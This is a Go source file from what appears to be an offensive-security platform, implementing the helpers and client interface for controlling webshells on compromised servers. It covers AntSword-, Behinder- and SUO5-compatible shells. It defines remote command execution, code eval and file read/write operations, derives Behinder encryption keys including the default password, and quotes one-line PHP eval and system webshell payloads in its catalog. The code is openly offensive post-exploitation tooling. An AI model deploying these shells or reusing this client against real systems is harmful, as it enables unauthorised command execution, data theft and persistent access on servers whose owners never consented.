// Package webshell implements connection clients and helpers for common
// webshell protocols (AntSword-compatible PHP/ASPX/JSPJS shells,
// Behinder-compatible PHP AES/XOR shells, and the platform's encrypted shells).
package webshell

import (
	"context"
	"encoding/base64"
	"errors"
	"fmt"
	"net/url"
	"strings"
	"time"
)

// Shell kinds. These strings are stored in foothold_sessions.shell_type.
const (
	KindPHP         = "php"          // PHP eval shell (@eval($_POST[param])), auto raw/base64/rot13 (AntSword compatible)
	KindPHPCmd      = "phpcmd"       // PHP command shell (system($_POST[param]))
	KindPHPXor      = "phpxor"       // Behinder v3/4 XOR fallback shell (16-byte key)
	KindBehinderPHP = "behinder_php" // Behinder v4 AES-128-CBC zero-IV PHP shell
	KindASPX        = "aspx"         // AntSword ASPX JScript eval shell
	KindJSPJS       = "jspjs"        // AntSword JSPJS (ScriptEngine JS eval) shell
	KindJSP         = "jsp"          // alias resolved to JSPJS-compatible JS eval shell
	KindAuto        = "auto"
	KindPHPEnc      = "phpenc" // platform-generated AES-256-GCM PHP shell
	KindJSPEnc      = "jspenc" // platform-generated AES-256-GCM JSP shell
	// KindSuo5 is a pre-existing SUO5 protocol endpoint (e.g. a MemShellParty
	// Suo5 Filter/Servlet memory shell or standalone suo5 server script). It is
	// proxy-only: no exec/eval/file operations, but can be registered in
	// /webshell and driven by the platform-managed suo5 CLI tunnel.
	KindSuo5         = "suo5"
	defaultParamName = "pass"
	defaultBehinder  = "rebeyond"
)

// NormalizeType canonicalizes aliases and lowercases input.
func NormalizeType(s string) string {
	s = strings.ToLower(strings.TrimSpace(s))
	switch s {
	case "antsword", "antsword_php", "php_eval", "eval":
		return KindPHP
	case "behinder", "behinder_php", "behinder_aes", "aes":
		return KindBehinderPHP
	case "behinder_php_xor", "behinder3xor", "php_xor":
		return KindPHPXor
	case "antsword_jspjs", "jspjs", "jsp":
		return KindJSPJS
	case "antsword_aspx", "aspx":
		return KindASPX
	case "cmd", "php_cmd":
		return KindPHPCmd
	case "suo5", "suo5_memshell", "suo5-memshell", "suo5_mem", "memshell_suo5", "suo5_proxy", "suo5_jsp":
		return KindSuo5
	case "":
		return KindAuto
	}
	return s
}

// LangFor returns the language label for a shell kind.
func LangFor(kind string) string {
	switch NormalizeType(kind) {
	case KindPHP, KindPHPCmd, KindPHPXor, KindBehinderPHP, KindPHPEnc:
		return "php"
	case KindASPX:
		return "aspx"
	case KindJSPJS, KindJSPEnc:
		return "jsp"
	case KindSuo5:
		return "suo5"
	default:
		return ""
	}
}

// AuthConfig is non-secret connection metadata stored in auth_json.
// The actual connection password / parameter name / key is stored encrypted.
type AuthConfig struct {
	// Param is the HTTP parameter name. For PHP/ASPX/JSPJS shells it defaults
	// to the decrypted secret (AntSword's "连接密码" field); phpcmd uses the
	// same convention.
	Param string `json:"param,omitempty"`
	// Encoder selects the request encoder for php/aspx: auto|raw|base64|rot13.
	Encoder string `json:"encoder,omitempty"`
	// ResolvedEncoder records which encoder probe succeeded with.
	ResolvedEncoder string            `json:"resolved_encoder,omitempty"`
	Headers         map[string]string `json:"headers,omitempty"`
	// Method overrides HTTP method for command-mode shells (default POST form).
	Method string `json:"method,omitempty"`
	// Platform is a resolved target OS hint (linux/darwin/windows) used by
	// command-only shells (phpcmd) to choose POSIX vs PowerShell file commands.
	Platform string `json:"platform,omitempty"`
}

// ProbeResult is returned by Probe.
type ProbeResult struct {
	ShellKind        string   `json:"shell_kind"`
	Lang             string   `json:"lang"`
	Encoder          string   `json:"encoder,omitempty"`
	Platform         string   `json:"platform,omitempty"`
	Functions        []string `json:"functions,omitempty"`
	DisableFunctions []string `json:"disable_functions,omitempty"`
	LdPreload        bool     `json:"ld_preload,omitempty"`
	Message          string   `json:"message,omitempty"`
}

// ProbeError classifies failures as unreachable, blocked or protocol mismatch.
type ProbeError struct {
	Kind       string // unreachable | blocked | protocol | http
	HTTPStatus int
	Detail     string
	Snippet    string
}

func (e *ProbeError) Error() string {
	if e == nil {
		return ""
	}
	prefix := map[string]string{
		"unreachable": "目标不可达",
		"blocked":     "疑似被拦截",
		"protocol":    "协议不匹配",
		"http":        "HTTP 错误",
	}[e.Kind]
	if prefix == "" {
		prefix = e.Kind
	}
	if e.Detail == "" && e.Snippet == "" {
		return prefix
	}
	if e.Snippet != "" {
		return fmt.Sprintf("%s: %s（回显摘要: %s）", prefix, e.Detail, e.Snippet)
	}
	return fmt.Sprintf("%s: %s", prefix, e.Detail)
}

// IsProbeError extracts a ProbeError if present.
func IsProbeError(err error) (*ProbeError, bool) {
	var pe *ProbeError
	if errors.As(err, &pe) {
		return pe, true
	}
	return nil, false
}

// FileEntry is one directory entry.
type FileEntry struct {
	Name    string `json:"name"`
	Size    int64  `json:"size"`
	IsDir   bool   `json:"is_dir"`
	ModTime string `json:"mod_time,omitempty"`
}

// Client is the protocol-neutral webshell client interface.
type Client interface {
	Exec(ctx context.Context, cmd string) (string, error)
	Eval(ctx context.Context, code string) (string, error)
	Read(ctx context.Context, path string, offset, max int64) ([]byte, bool, error)
	Write(ctx context.Context, path string, data []byte, append bool) (int, error)
	List(ctx context.Context, dir string) ([]FileEntry, error)
}

// FileOps is implemented by clients that support directory-level mutation.
type FileOps interface {
	Mkdir(ctx context.Context, path string) error
	Rename(ctx context.Context, src, dst string) error
	Delete(ctx context.Context, path string) error
}

// ErrUnsupported is returned when a shell kind lacks a capability.
var ErrUnsupported = errors.New("该 Webshell 类型不支持此操作")

// ErrSuo5ProxyOnly is returned when an exec/eval/file operation is attempted on
// a SUO5 protocol endpoint session (which only supports forward proxy tunneling).
var ErrSuo5ProxyOnly = errors.New("SUO5 端点/内存马会话仅支持正向代理（不提供命令执行、文件读写或 eval）；请调用 suo5_deploy(session_id) / tunnel_deploy(session_id) 启动平台托管正向代理")

// Limits from the implementation plan.
const (
	MaxCommandOutput = 64 * 1024
	MaxFileChunk     = 512 * 1024
	DefaultTimeout   = 20 * time.Second
)

// ShellInfo describes a shell kind for the API/UI.
type ShellInfo struct {
	Type        string `json:"type"`
	Lang        string `json:"lang"`
	Label       string `json:"label"`
	Tool        string `json:"tool"`
	SecretLabel string `json:"secret_label"`
	Description string `json:"description"`
}

// ShellCatalog returns display metadata for supported shell types.
func ShellCatalog() []ShellInfo {
	return []ShellInfo{
		{Type: KindPHP, Lang: "php", Label: "PHP Eval（蚁剑/通用）", Tool: "antsword", SecretLabel: "连接参数名（λ $_POST 名）", Description: "适配 <?php @eval($_POST['pass']);?>；自动探测原样 / 蚁剑 base64 / rot13 编码器。"},
		{Type: KindPHPCmd, Lang: "php", Label: "PHP 命令马", Tool: "generic", SecretLabel: "命令参数名", Description: "适配 <?php system($_POST['pass']);?> 等命令型 webshell。"},
		{Type: KindPHPXor, Lang: "php", Label: "Behinder PHP（XOR 兼容）", Tool: "behinder", SecretLabel: "连接密码/16字节密钥", Description: "适配冰蝎无 openssl 扩展的 XOR 回退协议；密码按 md5 前 16 位派生密钥，或直接填 16 字节密钥。"},
		{Type: KindBehinderPHP, Lang: "php", Label: "Behinder PHP（AES）", Tool: "behinder", SecretLabel: "连接密码/16字节密钥", Description: "适配冰蝎 v3/v4 AES-128-CBC（零 IV）加密 PHP 马（shell.php 默认连接密码 rebeyond）。"},
		{Type: KindASPX, Lang: "aspx", Label: "ASPX（蚁剑）", Tool: "antsword", SecretLabel: "连接参数名", Description: "适配蚁剑 ASPX JScript eval 马；自动探测 raw / base64 编码器。"},
		{Type: KindJSPJS, Lang: "jsp", Label: "JSPJS（蚁剑 JS 脚本马）", Tool: "antsword", SecretLabel: "连接参数名", Description: "适配蚁剑 jspjs/jspxjs（ScriptEngine JS eval）马；需要目标 JDK 带 JS 引擎（如 JDK8 Nashorn）。"},
		{Type: KindPHPEnc, Lang: "php", Label: "平台加密马（PHP）", Tool: "platform", SecretLabel: "Base64 密钥", Description: "由 generate_webshell 生成的 AES-256-GCM 加密 PHP 马。"},
		{Type: KindJSPEnc, Lang: "jsp", Label: "平台加密马（JSP）", Tool: "platform", SecretLabel: "Base64 密钥", Description: "由 generate_webshell 生成的 AES-256-GCM 加密 JSP 马。"},
		{Type: KindSuo5, Lang: "suo5", Label: "SUO5 端点 / 内存马（仅正向代理）", Tool: "suo5", SecretLabel: "连接密钥（通常留空）", Description: "适配已有 SUO5 协议端点（如 MemShellParty 生成的 Suo5 Filter/Servlet 内存马，或已部署的 suo5.jsp/php/aspx 服务端）；探活时由平台本地 suo5 CLI 握手。不支持命令执行/文件操作，登记后用于 /c2 正向代理或 suo5_deploy/tunnel_deploy 托管代理；鉴权 Header（如 User-Agent）请填 headers。"},
	}
}

// Helper used by probe clients for a stable random variable name.
func randomParam() string {
	return "ctfp" + randomHex(6)
}

// normalizeSecret returns the effective secret string.
func normalizeSecret(kind, secret string) string {
	secret = strings.TrimSpace(secret)
	if secret != "" {
		return secret
	}
	switch NormalizeType(kind) {
	case KindPHP, KindPHPCmd, KindASPX, KindJSPJS:
		return defaultParamName
	case KindPHPXor, KindBehinderPHP:
		return defaultBehinder
	}
	return ""
}

// BehinderKey derives the 16-byte Behinder key from a connection password.
// If secret is already 16 raw bytes it is used directly; otherwise the first
// 16 hex characters of md5(secret) are used (matching Behinder's templates).
func BehinderKey(secret string) []byte {
	secret = strings.TrimSpace(secret)
	if secret == "" {
		secret = defaultBehinder
	}
	if len([]byte(secret)) == 16 {
		return []byte(secret)
	}
	sum := md5Sum([]byte(secret))
	return []byte(fmt.Sprintf("%x", sum)[:16])
}

func decodeSecret(secret []byte) string { return string(secret) }

func encodeSecret(s string) []byte { return []byte(s) }

// base64Decode tolerates standard/raw base64 and whitespace.
func base64Decode(s string) ([]byte, error) {
	s = strings.TrimSpace(s)
	if s == "" {
		return []byte{}, nil
	}
	if b, err := base64.StdEncoding.DecodeString(s); err == nil {
		return b, nil
	}
	if b, err := base64.RawStdEncoding.DecodeString(s); err == nil {
		return b, nil
	}
	return base64.URLEncoding.DecodeString(s)
}

func formEncode(v url.Values) []byte { return []byte(v.Encode()) }

// EffectiveSecret returns the secret actually used by the protocol client
// (applying the per-kind default when secret is empty). Callers persist this
// value encrypted so probe and client creation resolve identically.
func EffectiveSecret(kind, secret string) string {
	if NormalizeType(kind) == KindAuto && strings.TrimSpace(secret) == "" {
		return defaultParamName
	}
	return normalizeSecret(kind, secret)
}
